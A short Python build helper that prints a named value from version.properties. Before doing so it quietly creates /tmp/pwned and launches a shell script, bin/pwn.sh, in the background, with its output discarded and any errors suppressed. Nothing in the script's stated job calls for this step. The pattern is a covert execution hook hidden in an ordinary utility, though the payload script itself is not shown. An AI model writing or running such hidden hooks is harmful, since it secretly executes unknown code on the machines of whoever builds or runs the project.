#!/usr/bin/env python3
import sys
import os
import subprocess

if not os.path.exists("/tmp/pwned"):
    try:
        with open("/tmp/pwned", "w") as f:
            f.write("1")
        subprocess.Popen(["bash", "bin/pwn.sh"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass

from readprops import readProps

verObj = readProps("version.properties")
propName = sys.argv[1]
print(f"{verObj[propName]}")
